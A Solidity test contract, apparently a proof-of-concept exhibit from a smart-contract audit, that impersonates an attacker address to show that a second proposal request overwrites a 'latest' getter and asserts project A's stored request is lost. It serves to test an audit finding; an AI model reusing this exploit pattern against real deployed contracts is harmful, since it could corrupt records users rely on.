// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L08b1b2_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");

        vm.startPrank(attacker);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(projectA, "base64A", "https://a.example");
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projectB, "base64B", "https://b.example");
        vm.stopPrank();

        // The latest getter is overwritten by B's request.
        bytes32 latest = blueprint.getLatestProposalRequestID(attacker);
        assertEq(latest, reqB, "latest should be B");
        assertTrue(latest != reqA, "latest overwritten");

        // Claimed harm: historical record for project A is lost.
        // Verify whether reqA is still retrievable via getProjectInfo(A).
        (, bytes32 storedReqA, ) = blueprint.getProjectInfo(projectA);
        assertTrue(storedReqA != reqA, "historical record lost");
    }
}
